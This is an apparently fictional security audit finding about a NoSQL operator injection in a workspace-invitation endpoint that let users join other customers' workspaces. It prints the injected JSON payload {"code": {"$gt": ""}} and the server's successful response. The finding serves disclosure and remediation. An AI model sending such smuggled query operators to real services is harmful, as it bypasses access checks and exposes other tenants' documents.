---
finding: OAFS-0057
finding_revision: 1
fictional: true
groups:
  - name: Workspace invitations
    risk: high
    rationale: >-
      Any signed-in user could join the workspace of another customer that had an open
      invitation, and read its documents.
    modifiers:
      - id: crosses-tenant-boundary
    arrangement: single
    items:
      - type: http-endpoint
        values: {method: POST, path: /api/invitations/accept, parameter: code, role: Member}
---

## Technical Details

The `code` parameter of `POST /api/invitations/accept` was included in a document database query. The following request changed the comparison operator of the query:

```http
POST /api/invitations/accept HTTP/1.1
Host: notes.example.com
Content-Type: application/json

{"code": {"$gt": ""}}
```

The response showed that the database processed the changed query:

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"workspace": "Second Test Workspace", "role": "member"}
```

The same request with a made-up text value returned `404 Not Found`. Testing was limited to one request, which accepted an invitation that had been created for the test.
